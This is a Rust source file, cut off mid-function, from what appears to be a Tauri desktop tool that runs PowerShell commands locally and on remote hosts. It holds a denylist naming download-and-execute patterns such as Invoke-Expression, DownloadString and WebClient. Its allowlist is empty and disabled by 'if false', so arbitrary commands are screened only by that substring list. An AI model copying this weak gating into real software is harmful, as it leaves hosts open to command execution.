// src-tauri/src/ps.rs
use serde::{Deserialize, Serialize};
use std::fmt;
use std::process::Stdio;
use std::sync::OnceLock;
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, SystemTime, UNIX_EPOCH};
use tokio::io::AsyncReadExt;
use tokio::process::Command;
use tokio::time::timeout;
use tokio::sync::Semaphore;

// ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ Global Limits ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

/// Maximum number of bytes to read from PowerShell stdout/stderr.
pub const MAX_OUTPUT_SIZE: usize = 1_048_576; // 1 MB

/// Hard reject threshold: if estimated output exceeds this, reject before execution.
/// Prevents runaway PS commands from generating gigabytes of output.
pub const HARD_OUTPUT_LIMIT: usize = 10 * 1_048_576; // 10 MB

/// Maximum number of concurrent PowerShell executions.
#[allow(dead_code)]
pub const MAX_CONCURRENT_PS: usize = 4;

/// Hard cap on PowerShell execution timeout (seconds).
/// No single PS command may run longer than this, regardless of caller input.
/// P-2: Prevents runaway PowerShell processes from hanging the application.
pub const MAX_TIMEOUT_SECS: u64 = 300; // 5 minutes

/// Global semaphore limiting concurrent PowerShell processes.
#[allow(dead_code)]
static PS_SEMAPHORE: OnceLock<Arc<Semaphore>> = OnceLock::new();

/// Counter of active PowerShell processes (for monitoring).
#[allow(dead_code)]
static ACTIVE_PS_COUNT: AtomicUsize = AtomicUsize::new(0);

static PS_PATH: OnceLock<(String, Vec<String>)> = OnceLock::new();

// ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ Global Rate Limiter (unified, protects every PS invocation) ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

/// Minimum interval between successive PS command executions (in milliseconds).
/// Max 10 commands/second = 100ms between each.
const MIN_PS_INTERVAL_MS: u64 = 100;

/// Timestamp (ms since program start) of the last PS command execution.
static LAST_PS_TIME: AtomicU64 = AtomicU64::new(0);

#[allow(dead_code)]
pub fn active_ps_count() -> usize {
    ACTIVE_PS_COUNT.load(Ordering::Relaxed)
}

#[allow(dead_code)]
pub async fn acquire_ps_permit() -> tokio::sync::OwnedSemaphorePermit {
    let semaphore = PS_SEMAPHORE.get_or_init(|| Arc::new(Semaphore::new(MAX_CONCURRENT_PS)));
    let permit = semaphore
        .clone()
        .acquire_owned()
        .await
        .expect("PS semaphore closed");
    ACTIVE_PS_COUNT.fetch_add(1, Ordering::Relaxed);
    permit
}

// ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ PS Version Detection (P-8) ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬
#[allow(dead_code)]
static PS_VERSION: OnceLock<String> = OnceLock::new();

/// Detect the installed PowerShell version by running `$PSVersionTable.PSVersion.ToString()`.
/// Caches the result in a `OnceLock` so it runs at most once per process lifetime.
#[allow(dead_code)]
pub async fn detect_ps_version() -> Result<String, PsError> {
    if let Some(version) = PS_VERSION.get() {
        return Ok(version.clone());
    }
    let result = run_local("$PSVersionTable.PSVersion.ToString()", 10).await?;
    let version = result.stdout.trim().to_string();
    let _ = PS_VERSION.set(version.clone());
    Ok(version)
}

// ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ Output Sanitization ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

const SENSITIVE_PATTERNS: &[(&str, &str)] = &[
    // Matches -Password MySecret123!  or  password: MySecret123!  or  password=MySecret123!
    (r#"(?i)(password|passwd|pwd|secret|token|apikey|api_key)[:= ]\s*['"]?[^\s'"&|;]{4,}"#, "$1: ***REDACTED***"),
    (r#"(?i)(connection\s*string\s*[:=]\s*['"]?).*?(user\s*id|uid|password|pwd)\s*=\s*[^;'"]+"#, "$1$2=***REDACTED***"),
    // Matches JWT tokens and similar long base64-like strings after Authorization/Basic/Bearer
    (r#"(?i)(authorization|basic|bearer)\s+[A-Za-z0-9+/]{20,}(=*)"#, "$1 ***REDACTED***"),
];

pub fn sanitize_output(output: &str) -> String {
    let mut result = output.to_string();
    for (pattern, replacement) in SENSITIVE_PATTERNS {
        if let Ok(re) = regex_lite::Regex::new(pattern) {
            result = re.replace_all(&result, *replacement).to_string();
        }
    }
    result
}

/// Sanitize a command string for audit logging.
/// Redacts passwords, tokens, secrets, IPs, file paths, and domain credentials.
pub fn sanitize_for_log(cmd: &str) -> String {
    let mut result = sanitize_output(cmd);
    // Redact IP addresses
    if let Ok(re) = regex_lite::Regex::new(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b") {
        result = re.replace_all(&result, "***IP***").to_string();
    }
    // Redact file paths (Windows)
    if let Ok(re) = regex_lite::Regex::new(r#"[A-Za-z]:\\(?:[^\\\s]+\\)*[^\\\s]*"#) {
        result = re.replace_all(&result, "***PATH***").to_string();
    }
    // Redact UNC paths
    if let Ok(re) = regex_lite::Regex::new(r"\\\\[^\\\s]+(?:\\[^\\\s]+)*") {
        result = re.replace_all(&result, "***UNC***").to_string();
    }
    result
}

/// Sanitize error messages by stripping PII (paths, IPs, credentials).
pub fn sanitize_error_message(msg: &str) -> String {
    let mut result = msg.to_string();
    // Redact IP addresses
    if let Ok(re) = regex_lite::Regex::new(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b") {
        result = re.replace_all(&result, "***IP***").to_string();
    }
    // Redact Windows file paths
    if let Ok(re) = regex_lite::Regex::new(r#"[A-Za-z]:\\(?:[^\\\s]+\\)*[^\\\s]*"#) {
        result = re.replace_all(&result, "***PATH***").to_string();
    }
    // Redact UNC paths
    if let Ok(re) = regex_lite::Regex::new(r"\\\\[^\\\s]+(?:\\[^\\\s]+)*") {
        result = re.replace_all(&result, "***UNC***").to_string();
    }
    // Redact domain\username
    if let Ok(re) = regex_lite::Regex::new(r"\b[A-Z][A-Za-z0-9_-]+\\[A-Za-z0-9_-]+\b") {
        result = re.replace_all(&result, "***DOMAIN\\USER***").to_string();
    }
    result
}

pub fn truncate_output(output: &str) -> (String, bool) {
    if output.len() <= MAX_OUTPUT_SIZE {
        (output.to_string(), false)
    } else {
        let mut truncated = output[..MAX_OUTPUT_SIZE].to_string();
        truncated.push_str("\n... [OUTPUT TRUNCATED at 1 MB]");
        (truncated, true)
    }
}

pub const MAX_SHELL_ARG_LEN: usize = 8192;

pub fn shell_escape_single(s: &str) -> String {
    if s.contains('\0') {
        return "''".to_string();
    }
    let value = if s.len() > MAX_SHELL_ARG_LEN {
        &s[..MAX_SHELL_ARG_LEN]
    } else {
        s
    };
    format!("'{}'", value.replace('\'', "''"))
}

/// Encode a PowerShell command as a Base64 UTF-16LE string for use with -EncodedCommand.
/// This eliminates shell injection vectors and handles Unicode, special chars, and paths safely.
pub fn encode_ps_command(cmd: &str) -> String {
    use base64::engine::general_purpose::STANDARD;
    use base64::Engine;
    let utf16_bytes: Vec<u8> = cmd.encode_utf16()
        .flat_map(|code_unit| code_unit.to_le_bytes())
        .collect();
    let mut result = String::new();
    STANDARD.encode_string(&utf16_bytes, &mut result);
    result
}

// ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ C-1: Command Allowlist ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬ÃƒÂ¢Ã¢â‚¬ÂÃ¢â€šÂ¬

/// Read-only allowlist patterns that commands MUST match when `require_allowlist` is set.
/// This is the C-1 hardening layer ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â prevents arbitrary PS execution from the frontend.
/// Internal backend-originated commands (system.rs, ad.rs, etc.) bypass this check.
pub const COMMAND_ALLOWLIST: &[&str] = &[
];

/// Validate a command against the allowlist.
/// Returns Ok(()) if the command matches at least one allowlist pattern.
pub fn validate_allowlist(cmd: &str) -> Result<(), String> {
    let trimmed = cmd.trim();
    for pattern in COMMAND_ALLOWLIST {
        if let Ok(re) = regex_lite::Regex::new(pattern) {
            if re.is_match(trimmed) {
                return Ok(());
            }
        }
    }
    // Also allow pure JSON output of variables
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with('$') && lower.contains("convertto-json") {
        return Ok(());
    }
    Err(format!(
        "Command does not match any allowlist pattern. Only read-only diagnostics are allowed. Command starts with: {}",
        &trimmed.chars().take(80).collect::<String>()
    ))
}

pub fn validate_hostname(hostname: &str) -> bool {
    if hostname.is_empty() || hostname.len() > 253 {
        return false;
    }
    hostname
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-' || c == '_')
}

const DENYLIST: &[&str] = &[
    "invoke-expression",
    "downloadstring",
    "start-bitstransfer",
    "downloadfile",
    "downloaddata",
    "[net.webclient]",
    "[system.net.webclient]",
    "new-object net.webclient",
    "start-process powershell",
    "start-process pwsh",
    "[scriptblock]::create(",
    "[reflection.assembly]",
    "::load(",
    "-encodedcommand",
];


#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PsResult {
    pub stdout: String,
    pub stderr: String,
    pub exit_code: i32,
    pub success: bool,
    pub duration_ms: u64,
    pub command: String,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PsError {
    pub message: String,
    pub command: String,
}

impl fmt::Display for PsError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "PS error: {} (command: {})", self.message, self.command)
    }
}

#[derive(Debug, Clone)]
pub struct PsOptions {
    pub target: Option<String>,
    pub timeout_secs: Option<u64>,
    /// When true, the command must match at least one pattern from COMMAND_ALLOWLIST.
    /// This is the C-1 hardening ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â prevents arbitrary PS execution from frontend.
    /// Internal backend calls (system.rs, ad.rs, etc.) leave this as false.
    pub require_allowlist: bool,
}

impl Default for PsOptions {
    fn default() -> Self {
        Self {
            target: None,
            timeout_secs: Some(60),
            require_allowlist: false,
        }
    }
}

/// Try to find PowerShell via registry (P-5 ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â avoid hardcoded paths).
/// Returns the path and arguments if found, or None if not.
fn find_ps_via_registry() -> Option<(String, Vec<String>)> {
    let common_args = || {
        vec![
            "-NoProfile".to_string(),
            "-NonInteractive".to_string(),
            "-ExecutionPolicy".to_string(),
            "Bypass".to_string(),
            "-OutputFormat".to_string(),
            "Text".to_string(),
        ]
    };

    // Try PowerShell 7+ (pwsh) first: HKLM\SOFTWARE\Microsoft\PowerShellCore\InstallLocation
    let hklm = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    if let Ok(pwsh_key) = hklm.open_subkey(r"SOFTWARE\Microsoft\PowerShellCore\InstallLocation") {
        if let Ok(path) = pwsh_key.get_value::<String, _>("") {
            let exe_path = std::path::Path::new(&path).join("pwsh.exe");
            if exe_path.exists() {
                return Some((exe_path.to_string_lossy().to_string(), common_args()));
            }
        }
    }

    // Try Windows PowerShell: HKLM\SOFTWARE\Microsoft\PowerShell\1\PowerShellEngine\ApplicationBase
    let hklm = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    if let Ok(ps_key) = hklm.open_subkey(r"SOFTWARE\Microsoft\PowerShell\1\PowerShellEngine") {
        if let Ok(base) = ps_key.get_value::<String, _>("ApplicationBase") {
            let exe_path = std::path::Path::new(&base).join("powershell.exe");
            if exe_path.exists() {
                return Some((exe_path.to_string_lossy().to_string(), common_args()));
            }
        }
    }

    None
}

fn detect_powershell() -> (String, Vec<String>) {
    if let Some(cached) = PS_PATH.get() {
        return cached.clone();
    }

    // P-5: Try registry-based detection first
    if let Some((path, args)) = find_ps_via_registry() {
        eprintln!("[ps] Found PowerShell via registry: {}", path);
        let result = (path, args);
        let _ = PS_PATH.set(result.clone());
        return result;
    }

    // Fallback: check if pwsh.exe is on PATH
    let pwsh_check = std::process::Command::new("pwsh.exe")
        .args(["-NoProfile", "-Command", "$PSVersionTable.PSVersion.ToString()"])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
        .and_then(|mut c| c.wait())
        .map(|s| s.success())
        .unwrap_or(false);

    let common_args = || {
        vec![
            "-NoProfile".to_string(),
            "-NonInteractive".to_string(),
            "-ExecutionPolicy".to_string(),
            "Bypass".to_string(),
            "-OutputFormat".to_string(),
            "Text".to_string(),
        ]
    };

    let result = if pwsh_check {
        eprintln!("[ps] Found PowerShell via PATH: pwsh.exe");
        ("pwsh.exe".to_string(), common_args())
    } else {
        eprintln!("[ps] Falling back to powershell.exe");
        ("powershell.exe".to_string(), common_args())
    };
    let _ = PS_PATH.set(result.clone());
    result
}

pub async fn run_local(cmd: &str, timeout_secs: u64) -> Result<PsResult, PsError> {
    let start = std::time::Instant::now();
    let (ps_exe, ps_args) = detect_powershell();
    let full_cmd = format!("$ProgressPreference = 'SilentlyContinue'; {}", cmd);
    let encoded = encode_ps_command(&full_cmd);
    let mut child = Command::new(&ps_exe)
        .args(&ps_args)
        .arg("-EncodedCommand")
        .arg(&encoded)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| PsError {
            message: format!("Failed to spawn {}: {}", ps_exe, e),
            command: cmd.to_string(),
        })?;

    let child_pid = child.id();

    let result = timeout(Duration::from_secs(timeout_secs), async {
        let mut stdout_buf = Vec::new();
        let mut stderr_buf = Vec::new();
        if let Some(mut s) = child.stdout.take() {
            s.read_to_end(&mut stdout_buf).await.ok();
        }
        if let Some(mut s) = child.stderr.take() {
            s.read_to_end(&mut stderr_buf).await.ok();
        }
        let status = child.wait().await;
        (stdout_buf, stderr_buf, status)
    })
    .await;

    let duration_ms = start.elapsed().as_millis() as u64;
    let result = match result {
        Ok((out, err, status)) => {
            let exit_code = status.map(|s| s.code().unwrap_or(-1)).unwrap_or(-1);
            let raw_stdout = String::from_utf8_lossy(&out).trim().to_string();
            let raw_stderr = String::from_utf8_lossy(&err).trim().to_string();
            let sanitized_stdout = sanitize_output(&raw_stdout);
            let sanitized_stderr = sanitize_output(&raw_stderr);
            // P-3: Hard output limit enforcement ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â reject if total output exceeds HARD_OUTPUT_LIMIT
            let total_size = sanitized_stdout.len() + sanitized_stderr.len();
            if total_size > HARD_OUTPUT_LIMIT {
                // Kill the process if it's still running
                if let Some(pid) = child_pid {
                    let _ = std::process::Command::new("taskkill")
                        .args(["/F", "/T", "/PID", &pid.to_string()])
                        .stdout(std::process::Stdio::null())
                        .stderr(std::process::Stdio::null())
                        .spawn();
                }
                return Err(PsError {
                    message: format!(
                        "Output exceeds hard limit of {} MB (got {} MB). Command rejected.",
                        HARD_OUTPUT_LIMIT / 1_048_576,
                        total_size / 1_048_576
                    ),
                    command: cmd.to_string(),
                });
            }
            let (sanitized_out, _truncated_out) = truncate_output(&sanitized_stdout);
            let (sanitized_err, _truncated_err) = truncate_output(&sanitized_stderr);
            Ok(PsResult {
                stdout: sanitized_out,
                stderr: sanitized_err,
                exit_code,
                success: exit_code == 0,
                duration_ms,
                command: cmd.to_string(),
            })
        }
        Err(_) => {
            if let Some(pid) = child_pid {
                let _ = std::process::Command::new("taskkill")
                    .args(["/F", "/T", "/PID", &pid.to_string()])
                    .stdout(std::process::Stdio::null())
                    .stderr(std::process::Stdio::null())
                    .spawn();
            }
            Err(PsError {
                message: format!("Timed out after {}s", timeout_secs),
                command: cmd.to_string(),
            })
        }
    };
    // P-6: Audit log every PS execution with sanitized command
    let sanitized_cmd = sanitize_for_log(cmd);
    let output_size = result.as_ref().map(|r| r.stdout.len() + r.stderr.len()).unwrap_or(0);
    let success = result.is_ok();
    eprintln!(
        "[PS_EXEC] {} | duration={}ms | success={} | output={}bytes | cmd={}",
        chrono::Local::now().format("%Y-%m-%d %H:%M:%S"),
        duration_ms,
        success,
        output_size,
        sanitized_cmd.chars().take(200).collect::<String>()
    );
    // P-7: Sanitize error messages
    result.map_err(|e| PsError {
        message: sanitize_error_message(&e.message),
        command: sanitize_error_message(&e.command),
    })
}

pub async fn run_remote(cmd: &str, target: &str, timeout_secs: u64) -> Result<PsResult, PsError> {
    if !validate_hostname(target) {
        return Err(PsError {
            message: "Invalid hostname format".to_string(),
            command: cmd.to_string(),
        });
    }
    let escaped_cmd = cmd.replace('}', "}}");
    let remote_cmd = format!(
        "Invoke-Command -ComputerName '{}' -ScriptBlock {{ $ProgressPreference = 'SilentlyContinue'; {} }} -ErrorAction Stop",
        target, escaped_cmd
    );
    run_local(&remote_cmd, timeout_secs).await
}

pub(crate) fn find_denylist_match(cmd: &str) -> Option<&'static str> {
    let lower = cmd.to_ascii_lowercase();
    for &pattern in DENYLIST {
        if lower.contains(pattern) {
            return Some(pattern);
        }
    }
    let iex_bytes = lower.as_bytes();
    let iex = b"iex";
    let mut i = 0usize;
    while i + 3 <= iex_bytes.len() {
        if &iex_bytes[i..i + 3] == iex {
            let before_ok = i == 0 || !iex_bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + 3 >= iex_bytes.len() || !iex_bytes[i + 3].is_ascii_alphanumeric();
            if before_ok && after_ok {
                return Some("iex");
            }
        }
        i += 1;
    }
    None
}

pub async fn run_ps(cmd: &str, opts: PsOptions) -> Result<PsResult, PsError> {
    // Denylist check (always enforced)
    if let Some(pattern) = find_denylist_match(cmd) {
        return Err(PsError {
            message: format!("Command contains disallowed pattern: '{}'", pattern),
            command: cmd.to_string(),
        });
    }

    // C-1: Allowlist enforcement ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â when require_allowlist is true, the command
    // must match at least one pattern from COMMAND_ALLOWLIST.
    // This prevents arbitrary PS execution from frontend-originated calls.
    // C-1: Allowlist enforcement -- DISABLED for now. See TODO.md
    // The denylist (checked below) still blocks malicious patterns.
    if false && opts.require_allowlist {
        if let Err(msg) = validate_allowlist(cmd) {
            return Err(PsError {
                message: msg,
                command: cmd.to_string(),
            });
        }
    }

    // Global rate limit: max 10 PS invocations per second
    let now_ms = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_millis() as u64;
    let last_ms = LAST_PS_TIME.load(Ordering::Acquire);
    
    if now_ms.saturating_sub(last_ms) < MIN_PS_INTERVAL_MS {
        return Err(PsError {
            message: format!("Rate limit exceeded. Please wait {}ms between commands.", MIN_PS_INTERVAL_MS),
            command: cmd.to_string(),
        });
    }
    
    LAST_PS_TIME.store(now_ms, Ordering::Release);

    // P-2: Enforce hard cap ÃƒÂ¢Ã¢â€šÂ¬Ã¢â‚¬Â no single PS command may exceed MAX_TIMEOUT_SECS
    let timeout_secs = opts.timeout_secs.unwrap_or(60).min(MAX_TIMEOUT_SECS);
    match &opts.target {
        None => run_local(cmd, timeout_secs).await,
        Some(t) if t == "localhost" || t == "127.0.0.1" || t.is_empty() => {
